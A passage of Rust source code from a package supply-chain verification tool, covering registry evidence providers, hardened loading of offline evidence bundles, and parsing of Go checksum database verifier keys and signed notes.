use crate::archive::MAX_COMPRESSED_BYTES;
use crate::error::LrdError;
use crate::model::{Ecosystem, PackageSource, RegistryFamily, TransparencyMode};
use base64::Engine;
use ed25519_compact::{KeyPair, PublicKey, Seed, Signature};
use serde::{Deserialize, Serialize};
use sha2::{Digest, Sha256};
use std::collections::{BTreeMap, HashMap, HashSet};
use std::fs;
use std::io::Read;
use std::net::{IpAddr, Ipv4Addr, Ipv6Addr};
use std::path::{Path, PathBuf};
use std::time::Duration;
use ureq::config::Config;
use ureq::http::Uri;
use ureq::unversioned::resolver::{DefaultResolver, ResolvedSocketAddrs, Resolver};
use ureq::unversioned::transport::{DefaultConnector, NextTimeout};

/// Official Go checksum database C2SP Ed25519 verifier key (`sum.golang.org`).
pub const OFFICIAL_GO_SUMDB_KEY: &str =
    "sum.golang.org+033de0ae+Ac4zctda0e5eza+HJyk9SxEdh+s3Ux18htTTAD8OuAn8";

const MAX_METADATA_BODY_BYTES: usize = 4 * 1024 * 1024;
/// Upper bound for an evidence bundle's `metadata.json`.
pub const MAX_BUNDLE_METADATA_BYTES: u64 = 64 * 1024 * 1024;
const MAX_REDIRECT_HOPS: usize = 3;

/// Authoritative package metadata obtained from a registry or offline evidence bundle.
#[derive(Debug, Clone, Default, Serialize, Deserialize)]
pub struct RegistryPackageMeta {
    /// Expected digests keyed by artifact key (e.g. `"crate"`, `"tarball"`, `"sdist:<file>"`, `"wheel:<file>"`, `"go:zip"`, `"go:mod"`).
    #[serde(default)]
    pub checksums: BTreeMap<String, String>,
    /// RFC 3339 UTC publish timestamp.
    pub published_at: Option<String>,
    /// Publishing account (e.g. `_npmUser`, crates.io `published_by`, PyPI uploader).
    pub publisher: Option<String>,
    /// Known maintainers/owners at the time of this version.
    #[serde(default)]
    pub maintainers: Vec<String>,
    /// Upstream source repository URL (used to detect org/account transfer).
    pub repository_url: Option<String>,
    #[serde(default)]
    pub yanked: bool,
    pub deprecated: Option<String>,
    /// Whether cryptographic build provenance / registry attestation is present.
    #[serde(default)]
    pub has_provenance: bool,
    /// Optional Go SumDB C2SP signed note + RFC 6962 inclusion proof.
    pub go_sumdb_proof: Option<GoSumdbProof>,
    /// Optional archive download URL for `--online` tarball inspection.
    pub archive_url: Option<String>,
    /// Download URLs keyed by the same artifact keys as `checksums` (e.g. every PyPI release
    /// file), so the artifacts actually locked can be inspected instead of the first one.
    #[serde(default)]
    pub artifact_urls: BTreeMap<String, String>,
}

/// Go checksum database lookup record, C2SP Ed25519 signed tree head, and optional RFC 6962 Merkle inclusion proof.
#[derive(Debug, Clone, Serialize, Deserialize)]
pub struct GoSumdbProof {
    pub record_id: u64,
    pub record_text: String,
    pub signed_note: String,
    pub verifier_key: Option<String>,
    /// Base64-encoded 32-byte RFC 6962 sibling hashes from leaf `record_id` to signed tree root.
    #[serde(default)]
    pub inclusion_hashes: Vec<String>,
}

/// Result of verifying a Go SumDB proof.
#[derive(Debug, Clone, Eq, PartialEq)]
pub struct GoSumdbVerification {
    /// Name of the trusted verifier key whose signature was checked.
    pub verifier_name: String,
    pub tree_size: u64,
    pub note_signature_verified: bool,
    pub inclusion_verified: bool,
}

/// Where a locked package comes from, for the purpose of evidence lookups.
#[derive(Debug, Clone, PartialEq, Eq, Hash)]
pub enum EvidenceOrigin {
    /// The ecosystem's official registry (crates.io, PyPI, npm, the Go module proxy).
    OfficialRegistry,
    /// Any other remote origin, identified by a stable qualifier: `registry:<url>`,
    /// `tarball:<url>` or `git:<url>[#<rev>]`. Official-registry evidence never applies.
    Other(String),
}

impl EvidenceOrigin {
    /// Origin of a locked source; `None` for local paths and workspace members, which have no
    /// registry evidence at all.
    pub fn from_source(source: &PackageSource) -> Option<Self> {
        match source {
            PackageSource::OfficialRegistry { .. } => Some(Self::OfficialRegistry),
            PackageSource::CustomRegistry { url } => Some(Self::Other(format!("registry:{url}"))),
            PackageSource::TarballUrl { url } => Some(Self::Other(format!("tarball:{url}"))),
            PackageSource::Git { url, rev, .. } => Some(Self::Other(match rev {
                Some(r) => format!("git:{url}#{r}"),
                None => format!("git:{url}"),
            })),
            PackageSource::Path { .. } | PackageSource::Workspace => None,
        }
    }

    pub fn is_official(&self) -> bool {
        matches!(self, Self::OfficialRegistry)
    }
}

/// Identity of the package whose evidence is requested: ecosystem, name, version and origin.
#[derive(Debug, Clone, PartialEq, Eq, Hash)]
pub struct EvidenceRequest {
    pub ecosystem: Ecosystem,
    pub name: String,
    pub version: String,
    pub origin: EvidenceOrigin,
}

impl EvidenceRequest {
    pub fn new(ecosystem: Ecosystem, name: &str, version: &str, origin: EvidenceOrigin) -> Self {
        Self {
            ecosystem,
            name: name.to_string(),
            version: version.to_string(),
            origin,
        }
    }

    /// Request for the official-registry release of `name@version`.
    pub fn official(ecosystem: Ecosystem, name: &str, version: &str) -> Self {
        Self::new(ecosystem, name, version, EvidenceOrigin::OfficialRegistry)
    }

    /// Evidence bundle key: `"<eco>:<name>@<version>"` for the official registry (unchanged
    /// format) and `"<eco>:<name>@<version>#<qualifier>"` for any other origin.
    pub fn bundle_key(&self) -> String {
        let base = EvidenceBundleProvider::package_key(self.ecosystem, &self.name, &self.version);
        match &self.origin {
            EvidenceOrigin::OfficialRegistry => base,
            EvidenceOrigin::Other(q) => format!("{base}#{q}"),
        }
    }

    /// Bundle key of one artifact of this package: `"<bundle_key>#artifact:<filename>"`, where
    /// `<filename>` is the artifact key without its `sdist:`/`wheel:` prefix (other artifact
    /// keys, such as `crate` or `go:zip`, are used as they are).
    pub fn artifact_bundle_key(&self, artifact: &str) -> String {
        format!(
            "{}#artifact:{}",
            self.bundle_key(),
            artifact_file_name(artifact)
        )
    }
}

/// File name part of an artifact key (`"wheel:<file>"` / `"sdist:<file>"` -> `<file>`).
pub fn artifact_file_name(artifact: &str) -> &str {
    artifact
        .strip_prefix("wheel:")
        .or_else(|| artifact.strip_prefix("sdist:"))
        .unwrap_or(artifact)
}

/// One artifact of a package to fetch for archive inspection.
#[derive(Debug, Clone, Copy, Default, PartialEq, Eq)]
pub struct ArchiveTarget<'a> {
    /// Artifact key (`"sdist:<file>"`, `"wheel:<file>"`, `"crate"`, `"go:zip"`, ...), if known.
    pub artifact: Option<&'a str>,
    /// Registry-provided download URL (never a lockfile URL).
    pub url: Option<&'a str>,
}

/// Archive retrieval failure.
#[derive(Debug, Clone, PartialEq, Eq)]
pub enum EvidenceError {
    /// The archive exceeds a download or read limit; it could not be inspected.
    LimitExceeded(String),
    /// Any other failure (network, refused URL, unreadable bundle file, ...).
    Unavailable(String),
}

impl std::fmt::Display for EvidenceError {
    fn fmt(&self, f: &mut std::fmt::Formatter<'_>) -> std::fmt::Result {
        match self {
            Self::LimitExceeded(m) | Self::Unavailable(m) => f.write_str(m),
        }
    }
}

impl From<EvidenceError> for String {
    fn from(e: EvidenceError) -> Self {
        e.to_string()
    }
}

impl From<BundleReadError> for EvidenceError {
    fn from(e: BundleReadError) -> Self {
        match e {
            BundleReadError::TooLarge(m) => Self::LimitExceeded(m),
            BundleReadError::Refused(m) => Self::Unavailable(m),
        }
    }
}

/// Abstraction supplying registry metadata and package archive bytes across offline,
/// air-gapped evidence bundle, and opt-in live HTTPS modes. Every request carries the
/// package's origin: providers must only answer with evidence for that origin.
pub trait EvidenceProvider {
    fn mode(&self) -> TransparencyMode;

    fn fetch_metadata(&self, req: &EvidenceRequest) -> Result<Option<RegistryPackageMeta>, String>;

    fn fetch_archive(
        &self,
        req: &EvidenceRequest,
        target: &ArchiveTarget<'_>,
    ) -> Result<Option<Vec<u8>>, EvidenceError>;

    /// File names (see [`artifact_file_name`]) of the artifacts of `req` for which the
    /// provider holds an artifact-specific archive, so they can be requested even when the
    /// metadata lists no per-artifact URLs. Registries answer per URL instead: empty.
    /// At most [`MAX_ARCHIVE_CANDIDATES`] names are returned.
    fn artifact_archives(&self, _req: &EvidenceRequest) -> HashSet<String> {
        HashSet::new()
    }

    /// Whether the provider's inventory holds any archive for `req` (package-level or
    /// artifact-specific), regardless of which archives are requested. Only evidence
    /// bundles keep an inventory; registries answer per request: `false`.
    fn holds_archives(&self, _req: &EvidenceRequest) -> bool {
        false
    }

    /// Whether this provider supplies archives for inspection at all (an evidence bundle,
    /// or a live registry with archive fetching enabled). Coverage gaps (artifacts not
    /// inspected) are only findings when it does.
    fn fetches_archives(&self) -> bool {
        false
    }
}

/// Default zero-network provider (performs structural + typosquat checks only).
#[derive(Debug, Default, Clone, Copy)]
pub struct OfflineProvider;

impl EvidenceProvider for OfflineProvider {
    fn mode(&self) -> TransparencyMode {
        TransparencyMode::Offline
    }

    fn fetch_metadata(
        &self,
        _req: &EvidenceRequest,
    ) -> Result<Option<RegistryPackageMeta>, String> {
        Ok(None)
    }

    fn fetch_archive(
        &self,
        _req: &EvidenceRequest,
        _target: &ArchiveTarget<'_>,
    ) -> Result<Option<Vec<u8>>, EvidenceError> {
        Ok(None)
    }
}

/// On-disk JSON envelope for `--bundle <dir>/metadata.json`.
#[derive(Debug, Clone, Default, Serialize, Deserialize)]
pub struct BundleManifest {
    /// Registry metadata keyed like `archives`.
    #[serde(default)]
    pub packages: BTreeMap<String, RegistryPackageMeta>,
    /// Optional mapping from package key -> relative filename under `archives/`. Keys use the
    /// same format as `packages`: `"<eco>:<name>@<version>"` for official-registry packages and
    /// `"<eco>:<name>@<version>#<origin>"` (see [`EvidenceRequest::bundle_key`]) for others.
    /// Appending `"#artifact:<filename>"` (e.g. a wheel file name) keys the archive of one
    /// specific artifact; see [`EvidenceRequest::artifact_bundle_key`].
    #[serde(default)]
    pub archives: BTreeMap<String, String>,
}

/// Deterministic air-gapped / replay provider backed by an in-memory map or local bundle directory.
#[derive(Debug, Clone, Default)]
pub struct EvidenceBundleProvider {
    metadata: HashMap<String, RegistryPackageMeta>,
    memory_archives: BTreeMap<String, Vec<u8>>,
    archive_files: BTreeMap<String, PathBuf>,
    /// Canonical bundle directory (set by [`Self::load_dir`]).
    bundle_root: Option<PathBuf>,
}

impl EvidenceBundleProvider {
    pub fn new() -> Self {
        Self::default()
    }

    #[cfg(test)]
    pub(crate) fn metadata_values(&self) -> impl Iterator<Item = &RegistryPackageMeta> {
        self.metadata.values()
    }

    /// Normalize an evidence bundle key prefix to its canonical `RegistryFamily` prefix
    /// (`npm:`, `pypi:`, `cargo:`, `go:`), mapping legacy v0.1.0 prefixes (`pnpm:` -> `npm:`,
    /// `uv:` -> `pypi:`, `poetry:` -> `pypi:`).
    pub fn normalize_bundle_key(key: &str) -> String {
        let Some((prefix, rest)) = key.split_once(':') else {
            return key.to_string();
        };
        match prefix.to_ascii_lowercase().as_str() {
            "npm" | "pnpm" => format!("npm:{rest}"),
            "pypi" | "uv" | "poetry" => format!("pypi:{rest}"),
            "cargo" => format!("cargo:{rest}"),
            "go" | "gosum" => format!("go:{rest}"),
            _ => key.to_string(),
        }
    }

    pub fn package_key(eco: Ecosystem, name: &str, version: &str) -> String {
        format!("{}:{name}@{version}", eco.registry_family().as_str())
    }

    pub fn insert_metadata(
        &mut self,
        eco: Ecosystem,
        name: &str,
        version: &str,
        meta: RegistryPackageMeta,
    ) {
        self.metadata
            .insert(Self::package_key(eco, name, version), meta);
    }

    pub fn insert_archive(
        &mut self,
        eco: Ecosystem,
        name: &str,
        version: &str,
        archive_bytes: Vec<u8>,
    ) {
        self.memory_archives
            .insert(Self::package_key(eco, name, version), archive_bytes);
    }

    /// Insert metadata for a specific origin (keyed by [`EvidenceRequest::bundle_key`]).
    pub fn insert_metadata_for(&mut self, req: &EvidenceRequest, meta: RegistryPackageMeta) {
        self.metadata.insert(req.bundle_key(), meta);
    }

    /// Insert an archive for a specific origin (keyed by [`EvidenceRequest::bundle_key`]).
    pub fn insert_archive_for(&mut self, req: &EvidenceRequest, archive_bytes: Vec<u8>) {
        self.memory_archives.insert(req.bundle_key(), archive_bytes);
    }

    /// Insert the archive of one specific artifact (keyed by
    /// [`EvidenceRequest::artifact_bundle_key`]).
    pub fn insert_artifact_archive_for(
        &mut self,
        req: &EvidenceRequest,
        artifact: &str,
        archive_bytes: Vec<u8>,
    ) {
        self.memory_archives
            .insert(req.artifact_bundle_key(artifact), archive_bytes);
    }

    /// Load an air-gapped evidence bundle directory containing `metadata.json` and optional `archives/`.
    ///
    /// Every bundle file must be a regular file (not a symlink, FIFO, device or directory) whose
    /// canonical path stays inside the canonical bundle directory; files are read once from the
    /// opened descriptor through a bounded reader.
    ///
    /// Only supported on Unix-like systems, where the identity (device and inode) of the opened
    /// file can be compared with the file the checked path names, before and after the open.
    /// Elsewhere the bundle is refused rather than read with a weaker check.
    pub fn load_dir(dir: &Path) -> Result<Self, LrdError> {
        if !cfg!(unix) {
            return Err(LrdError::Transparency(BUNDLES_UNSUPPORTED.to_string()));
        }
        let root = fs::canonicalize(dir).map_err(|e| {
            LrdError::Transparency(format!(
                "cannot open bundle directory '{}': {e}",
                dir.display()
            ))
        })?;
        let raw = read_bundle_file(
            &root.join("metadata.json"),
            &root,
            MAX_BUNDLE_METADATA_BYTES,
            "bundle metadata.json",
        )
        .map_err(|e| LrdError::Transparency(e.to_string()))?;
        let manifest: BundleManifest = serde_json::from_slice(&raw)
            .map_err(|e| LrdError::Transparency(format!("invalid bundle metadata.json: {e}")))?;

        let mut provider = Self {
            bundle_root: Some(root.clone()),
            ..Self::default()
        };
        for (k, m) in manifest.packages {
            let canon = Self::normalize_bundle_key(&k);
            if provider.metadata.contains_key(&canon) {
                return Err(LrdError::Transparency(format!(
                    "conflicting duplicate canonical bundle metadata key '{canon}' (from '{k}')"
                )));
            }
            provider.metadata.insert(canon, m);
        }

        let archives_dir = root.join("archives");
        for (k, rel) in manifest.archives {
            if rel.is_empty()
                || rel.split('/').any(|c| c == ".." || c.is_empty())
                || rel.starts_with('/')
                || rel.contains('\\')
                || rel.contains('\0')
            {
                return Err(LrdError::Transparency(format!(
                    "unsafe bundle archive path '{rel}'"
                )));
            }
            let path = archives_dir.join(&rel);
            // Validate entries that exist now (missing files are reported when fetched).
            if fs::symlink_metadata(&path).is_ok() {
                check_bundle_file(&path, &root, "bundle archive")
                    .map_err(|e| LrdError::Transparency(e.to_string()))?;
            }
            let canon = Self::normalize_bundle_key(&k);
            if provider.archive_files.contains_key(&canon) {
                return Err(LrdError::Transparency(format!(
                    "conflicting duplicate canonical bundle archive key '{canon}' (from '{k}')"
                )));
            }
            provider.archive_files.insert(canon, path);
        }

        Ok(provider)
    }
}

/// Why [`open_regular_file`] refused a path.
#[derive(Debug)]
pub enum OpenRegularError {
    /// The path could not be opened or its descriptor could not be examined.
    Io(std::io::Error),
    /// The opened descriptor is not a regular file (FIFO, device, socket, directory).
    NotRegular,
    /// The open did not complete within [`OPEN_TIMEOUT`] (e.g. a FIFO without a writer on a
    /// target without a known non-blocking open flag): not a regular file or not openable.
    TimedOut,
}

impl std::fmt::Display for OpenRegularError {
    fn fmt(&self, f: &mut std::fmt::Formatter<'_>) -> std::fmt::Result {
        match self {
            Self::Io(e) => write!(f, "{e}"),
            Self::NotRegular => f.write_str("not a regular file"),
            Self::TimedOut => write!(
                f,
                "not a regular file or not openable (open did not complete within {} s)",
                OPEN_TIMEOUT.as_secs()
            ),
        }
    }
}

/// How long [`open_regular_file`] waits for an open on targets without a known non-blocking
/// open flag before refusing the path.
pub const OPEN_TIMEOUT: Duration = Duration::from_secs(2);

/// `O_NONBLOCK` for the targets whose value is known without a libc dependency.
#[cfg(all(
    any(target_os = "linux", target_os = "android"),
    not(any(
        target_arch = "mips",
        target_arch = "mips64",
        target_arch = "sparc",
        target_arch = "sparc64"
    ))
))]
const NONBLOCK_FLAG: Option<i32> = Some(0o4000);
#[cfg(any(
    target_os = "macos",
    target_os = "ios",
    target_os = "freebsd",
    target_os = "openbsd",
    target_os = "netbsd",
    target_os = "dragonfly"
))]
const NONBLOCK_FLAG: Option<i32> = Some(0x0004);
#[cfg(all(
    unix,
    not(any(
        all(
            any(target_os = "linux", target_os = "android"),
            not(any(
                target_arch = "mips",
                target_arch = "mips64",
                target_arch = "sparc",
                target_arch = "sparc64"
            ))
        ),
        target_os = "macos",
        target_os = "ios",
        target_os = "freebsd",
        target_os = "openbsd",
        target_os = "netbsd",
        target_os = "dragonfly"
    ))
))]
const NONBLOCK_FLAG: Option<i32> = None;

/// Open `path` read-only and require that the opened handle is a regular file.
///
/// On Unix targets with a known `O_NONBLOCK` value the file is opened non-blocking, so a FIFO
/// or device (including one swapped in after an earlier path check) cannot block the open.
/// On every other target (other Unix targets, Windows, ...) the open runs on a helper thread
/// and is abandoned after [`OPEN_TIMEOUT`], refusing the path as not a regular file or not
/// openable (the helper thread stays blocked until the open returns). Either way the opened
/// handle is then examined (`fstat` / handle metadata) and anything but a regular file is
/// refused before a byte is read. For a regular file the flag has no effect on reads.
pub fn open_regular_file(path: &Path) -> Result<(fs::File, fs::Metadata), OpenRegularError> {
    #[cfg(unix)]
    if let Some(flag) = NONBLOCK_FLAG {
        use std::os::unix::fs::OpenOptionsExt;
        let file = fs::OpenOptions::new()
            .read(true)
            .custom_flags(flag)
            .open(path)
            .map_err(OpenRegularError::Io)?;
        return regular_handle(file);
    }
    open_regular_file_with(path, |p| fs::File::open(p), OPEN_TIMEOUT)
}

/// The opened handle with its metadata, if it is a regular file.
fn regular_handle(file: fs::File) -> Result<(fs::File, fs::Metadata), OpenRegularError> {
    let meta = file.metadata().map_err(OpenRegularError::Io)?;
    if !meta.is_file() {
        return Err(OpenRegularError::NotRegular);
    }
    Ok((file, meta))
}

/// Portable open: `opener` runs on a helper thread and is given up on after `timeout`; the
/// resulting handle must be a regular file. Obvious non-regular paths are refused up front
/// without spawning a thread (the handle check below is what is relied on).
fn open_regular_file_with<F>(
    path: &Path,
    opener: F,
    timeout: Duration,
) -> Result<(fs::File, fs::Metadata), OpenRegularError>
where
    F: FnOnce(&Path) -> std::io::Result<fs::File> + Send + 'static,
{
    if fs::metadata(path).is_ok_and(|m| !m.is_file()) {
        return Err(OpenRegularError::NotRegular);
    }
    let (tx, rx) = std::sync::mpsc::channel();
    let owned = path.to_path_buf();
    std::thread::Builder::new()
        .name("open-input".to_string())
        .spawn(move || {
            let _ = tx.send(opener(&owned));
        })
        .map_err(OpenRegularError::Io)?;
    match rx.recv_timeout(timeout) {
        Ok(opened) => regular_handle(opened.map_err(OpenRegularError::Io)?),
        Err(_) => Err(OpenRegularError::TimedOut),
    }
}

/// Why evidence bundle directories are refused on non-Unix targets.
pub const BUNDLES_UNSUPPORTED: &str = "evidence bundles are supported on Unix-like systems only, where the opened file's identity can be verified";

/// Whether two metadata records describe the same file: device and inode on Unix. Other
/// targets cannot establish file identity from metadata, so nothing is the same file there
/// (bundle directories are refused up front, see [`EvidenceBundleProvider::load_dir`]).
fn same_file(a: &fs::Metadata, b: &fs::Metadata) -> bool {
    #[cfg(unix)]
    {
        use std::os::unix::fs::MetadataExt;
        a.dev() == b.dev() && a.ino() == b.ino()
    }
    #[cfg(not(unix))]
    {
        let _ = (a, b);
        false
    }
}

/// Failure reading a bundle file.
#[derive(Debug, Clone, PartialEq, Eq)]
pub(crate) enum BundleReadError {
    /// The file exceeds its byte limit.
    TooLarge(String),
    /// Missing, unreadable, not a regular file, a symlink, or outside the bundle.
    Refused(String),
}

impl std::fmt::Display for BundleReadError {
    fn fmt(&self, f: &mut std::fmt::Formatter<'_>) -> std::fmt::Result {
        match self {
            Self::TooLarge(m) | Self::Refused(m) => f.write_str(m),
        }
    }
}

/// Check that `path` is a regular, non-symlink file whose canonical path is inside `root`
/// (already canonical). Returns the canonical path and its link metadata.
fn check_bundle_file(
    path: &Path,
    root: &Path,
    what: &str,
) -> Result<(PathBuf, fs::Metadata), BundleReadError> {
    let shown = path.display();
    let lmeta = fs::symlink_metadata(path)
        .map_err(|e| BundleReadError::Refused(format!("cannot stat {what} '{shown}': {e}")))?;
    if lmeta.file_type().is_symlink() {
        return Err(BundleReadError::Refused(format!(
            "refusing {what} '{shown}': symbolic links are not allowed in evidence bundles"
        )));
    }
    if !lmeta.is_file() {
        return Err(BundleReadError::Refused(format!(
            "refusing {what} '{shown}': not a regular file"
        )));
    }
    let canon = fs::canonicalize(path)
        .map_err(|e| BundleReadError::Refused(format!("cannot resolve {what} '{shown}': {e}")))?;
    if !canon.starts_with(root) {
        return Err(BundleReadError::Refused(format!(
            "refusing {what} '{shown}': resolves outside the bundle directory"
        )));
    }
    Ok((canon, lmeta))
}

/// Open a validated bundle file once (without blocking, see [`open_regular_file`]) and read at
/// most `max` bytes from that descriptor.
fn read_bundle_file(
    path: &Path,
    root: &Path,
    max: u64,
    what: &str,
) -> Result<Vec<u8>, BundleReadError> {
    read_bundle_file_with(path, root, max, what, &open_regular_file)
}

/// Opens a checked bundle file (injectable for tests).
type BundleOpener<'a> = &'a dyn Fn(&Path) -> Result<(fs::File, fs::Metadata), OpenRegularError>;

/// [`read_bundle_file`] with the open step supplied by `open`.
fn read_bundle_file_with(
    path: &Path,
    root: &Path,
    max: u64,
    what: &str,
    open: BundleOpener<'_>,
) -> Result<Vec<u8>, BundleReadError> {
    let (canon, lmeta) = check_bundle_file(path, root, what)?;
    let shown = path.display();
    let (file, fmeta) = open(&canon).map_err(|e| match e {
        OpenRegularError::Io(e) => {
            BundleReadError::Refused(format!("cannot open {what} '{shown}': {e}"))
        }
        OpenRegularError::NotRegular => {
            BundleReadError::Refused(format!("refusing {what} '{shown}': not a regular file"))
        }
        OpenRegularError::TimedOut => BundleReadError::Refused(format!(
            "refusing {what} '{shown}': {}",
            OpenRegularError::TimedOut
        )),
    })?;
    // Containment is verified again after the open: the path must still resolve to the same
    // place inside the bundle, and the opened handle must be the file found there.
    let changed = || {
        BundleReadError::Refused(format!(
            "refusing {what} '{shown}': file changed while it was being opened"
        ))
    };
    let after = fs::canonicalize(path).map_err(|_| changed())?;
    if !after.starts_with(root) {
        return Err(BundleReadError::Refused(format!(
            "refusing {what} '{shown}': resolves outside the bundle directory"
        )));
    }
    if after != canon {
        return Err(changed());
    }
    let ameta = fs::symlink_metadata(&after).map_err(|_| changed())?;
    if !same_file(&fmeta, &lmeta) || !same_file(&fmeta, &ameta) {
        return Err(changed());
    }
    if fmeta.len() > max {
        return Err(BundleReadError::TooLarge(format!(
            "{what} '{shown}' ({} bytes) exceeds the {max} byte limit",
            fmeta.len()
        )));
    }
    let mut buf = Vec::new();
    file.take(max + 1)
        .read_to_end(&mut buf)
        .map_err(|e| BundleReadError::Refused(format!("cannot read {what} '{shown}': {e}")))?;
    if buf.len() as u64 > max {
        return Err(BundleReadError::TooLarge(format!(
            "{what} '{shown}' exceeds the {max} byte limit"
        )));
    }
    Ok(buf)
}

impl EvidenceProvider for EvidenceBundleProvider {
    fn mode(&self) -> TransparencyMode {
        TransparencyMode::Bundle
    }

    /// Exact-key lookup: official-registry packages use `"<eco>:<name>@<version>"`, other
    /// origins only ever match their origin-qualified key, never the official entry.
    fn fetch_metadata(&self, req: &EvidenceRequest) -> Result<Option<RegistryPackageMeta>, String> {
        Ok(self.metadata.get(&req.bundle_key()).cloned())
    }

    /// Artifact-specific archives (`"<key>#artifact:<filename>"`) are used when present. The
    /// package-level archive (`"<key>"`) only serves the package's default artifact: a request
    /// without an artifact, a single-artifact ecosystem (`crate`, `tarball`, `go:zip`), or the
    /// artifact whose URL is the metadata's `archive_url`. It is never returned for another
    /// specific sdist or wheel.
    fn fetch_archive(
        &self,
        req: &EvidenceRequest,
        target: &ArchiveTarget<'_>,
    ) -> Result<Option<Vec<u8>>, EvidenceError> {
        if let Some(artifact) = target.artifact {
            if let Some(bytes) = self.archive_by_key(&req.artifact_bundle_key(artifact))? {
                return Ok(Some(bytes));
            }
            let per_file = artifact.starts_with("wheel:") || artifact.starts_with("sdist:");
            let is_default = !per_file
                || target.url.is_some_and(|u| {
                    self.metadata
                        .get(&req.bundle_key())
                        .and_then(|m| m.archive_url.as_deref())
                        == Some(u)
                });
            if !is_default {
                return Ok(None);
            }
        }
        self.archive_by_key(&req.bundle_key())
    }

    fn fetches_archives(&self) -> bool {
        true
    }

    /// Inventory lookup: the package-level key, or the first key under the package's
    /// artifact prefix (two ordered-map lookups per store).
    fn holds_archives(&self, req: &EvidenceRequest) -> bool {
        let key = req.bundle_key();
        if self.memory_archives.contains_key(&key) || self.archive_files.contains_key(&key) {
            return true;
        }
        let prefix = format!("{key}#artifact:");
        self.memory_archives
            .range(prefix.clone()..)
            .next()
            .is_some_and(|(k, _)| k.starts_with(&prefix))
            || self
                .archive_files
                .range(prefix.clone()..)
                .next()
                .is_some_and(|(k, _)| k.starts_with(&prefix))
    }

    /// Set-based and bounded: each stored key under the package's artifact prefix is visited
    /// once, and enumeration stops after [`MAX_ARCHIVE_CANDIDATES`] distinct names.
    fn artifact_archives(&self, req: &EvidenceRequest) -> HashSet<String> {
        let prefix = format!("{}#artifact:", req.bundle_key());
        let mut out: HashSet<String> = HashSet::new();
        let keys = self
            .memory_archives
            .range(prefix.clone()..)
            .map(|(k, _)| k)
            .take_while(|k| k.starts_with(&prefix))
            .chain(
                self.archive_files
                    .range(prefix.clone()..)
                    .map(|(k, _)| k)
                    .take_while(|k| k.starts_with(&prefix)),
            );
        for k in keys {
            if out.len() >= MAX_ARCHIVE_CANDIDATES {
                break;
            }
            count_plan_ops(1);
            out.insert(k[prefix.len()..].to_string());
        }
        out
    }
}

impl EvidenceBundleProvider {
    /// Archive stored under exactly `key` (in memory or as a bundle file).
    fn archive_by_key(&self, key: &str) -> Result<Option<Vec<u8>>, EvidenceError> {
        if let Some(bytes) = self.memory_archives.get(key) {
            if bytes.len() > MAX_COMPRESSED_BYTES {
                return Err(EvidenceError::LimitExceeded(format!(
                    "bundle archive for {key} ({} bytes) exceeds the {MAX_COMPRESSED_BYTES} byte limit",
                    bytes.len()
                )));
            }
            return Ok(Some(bytes.clone()));
        }
        if let Some(path) = self.archive_files.get(key) {
            let root = self.bundle_root.as_deref().ok_or_else(|| {
                EvidenceError::Unavailable("bundle archive without a bundle directory".to_string())
            })?;
            let bytes =
                read_bundle_file(path, root, MAX_COMPRESSED_BYTES as u64, "bundle archive")?;
            return Ok(Some(bytes));
        }
        Ok(None)
    }
}

/// Maximum number of candidate artifacts (locked artifacts of one package version, bundle
/// archive names, registry release files) considered when planning archive inspection.
/// Locked artifacts beyond it are reported as not inspected.
pub const MAX_ARCHIVE_CANDIDATES: usize = 4_096;

#[cfg(test)]
thread_local! {
    /// Test-only count of comparisons/lookups performed while planning archive inspection.
    pub(crate) static PLAN_OPS: std::cell::Cell<u64> = const { std::cell::Cell::new(0) };
}

/// Record `n` archive-planning comparisons (test builds only).
#[inline]
pub(crate) fn count_plan_ops(n: usize) {
    #[cfg(test)]
    PLAN_OPS.with(|c| c.set(c.get().saturating_add(n as u64)));
    #[cfg(not(test))]
    let _ = n;
}

// ---------------------------------------------------------------------------
// Go SumDB C2SP Ed25519 Signed-Note + RFC 6962 Merkle Inclusion Verification
// ---------------------------------------------------------------------------

#[derive(Debug, Clone)]
pub struct C2spVerifierKey {
    pub name: String,
    pub key_hash: [u8; 4],
    pub public_key: [u8; 32],
}

/// Parse a C2SP / Go signed-note verifier key:
/// `<name>+<hex4>+<base64(0x01 || 32-byte-ed25519-pubkey)>`
pub fn parse_c2sp_verifier_key(vkey: &str) -> Result<C2spVerifierKey, LrdError> {
    let parts: Vec<&str> = vkey.trim().splitn(3, '+').collect();
    if parts.len() != 3 {
        return Err(LrdError::Transparency(
            "invalid C2SP verifier key format (expected name+hash+key)".to_string(),
        ));
    }
    let name = parts[0].to_string();
    let hash_bytes = hex::decode(parts[1]).map_err(|_| {
        LrdError::Transparency("invalid hex key hash in C2SP verifier key".to_string())
    })?;
    if hash_bytes.len() != 4 {
        return Err(LrdError::Transparency(
            "C2SP verifier key hash must be 4 bytes".to_string(),
        ));
    }
    let key_blob = base64::engine::general_purpose::STANDARD
        .decode(parts[2])
        .map_err(|_| {
            LrdError::Transparency("invalid base64 key in C2SP verifier key".to_string())
        })?;
    if key_blob.len() != 33 || key_blob[0] != 0x01 {
        return Err(LrdError::Transparency(
            "unsupported C2SP key algorithm (expected 0x01 Ed25519)".to_string(),
        ));
    }

    // Verify 4-byte key hash = SHA256(name || "\n" || key_blob)[..4]
    let mut h = Sha256::new();
    h.update(name.as_bytes());
    h.update(b"\n");
    h.update(&key_blob);
    let digest = h.finalize();
    if digest[..4] != hash_bytes[..] {
        return Err(LrdError::Transparency(
            "C2SP verifier key hash mismatch".to_string(),
        ));
    }

    let mut key_hash = [0u8; 4];
    key_hash.copy_from_slice(&hash_bytes);
    let mut public_key = [0u8; 32];
    public_key.copy_from_slice(&key_blob[1..33]);

    Ok(C2spVerifierKey {
        name,
        key_hash,
        public_key,
    })
}

/// Signed body plus `(signer_name, base64_signature)` pairs of a signed note.
pub type SignedNoteParts<'a> = (&'a str, Vec<(&'a str, &'a str)>);

/// Split a C2SP / Go signed note into `(signed_body, signature_lines)` exactly like Go's
/// `golang.org/x/mod/sumdb/note` package: the note must end in `\n`, the body is everything up to
/// and including the newline before the LAST blank line, and every following line must be a
/// well-formed `— <name> <base64>` signature line.
pub fn split_signed_note(note: &str) -> Result<SignedNoteParts<'_>, LrdError> {
    if !note.ends_with('\n') {
        return Err(LrdError::Transparency(
            "malformed signed note: missing trailing newline".to_string(),
        ));
    }
    let split = note.rfind("\n\n").ok_or_else(|| {
        LrdError::Transparency("signed note missing blank-line separator".to_string())
    })?;
    let body = &note[..split + 1];
    let sig_block = &note[split + 2..];
    let mut sigs = Vec::new();
    for line in sig_block[..sig_block.len().saturating_sub(1)].split('\n') {
        let rest = line.strip_prefix("\u{2014} ").ok_or_else(|| {
            LrdError::Transparency("malformed signed note: invalid signature line".to_string())
        })?;
